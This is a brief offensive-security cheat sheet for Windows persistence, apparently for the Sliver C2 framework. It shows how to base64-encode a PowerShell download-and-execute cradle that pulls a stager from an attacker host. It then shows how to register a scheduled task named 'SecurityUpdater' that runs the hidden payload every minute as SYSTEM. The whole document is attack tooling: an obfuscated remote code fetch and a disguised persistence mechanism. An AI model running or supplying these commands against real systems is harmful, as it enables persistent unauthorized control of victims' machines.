# Scheduled Tasks

### 1) Execute Method

Convert our payload to Base64 using the UTF-16LE encoding

```
echo -en "iex(new-object net.webclient).downloadString('http://ATTACKER_IP:PORT/stager.txt')" | iconv -t UTF-16LE | base64 -w 0
```

Create the scheduled task

```
sliver (BEACON) > execute powershell 'schtasks /create /sc minute /mo 1 /tn SecurityUpdater /tr "powershell.exe -enc BASE64_ENCODED_COMMAND /ru SYSTEM'
```
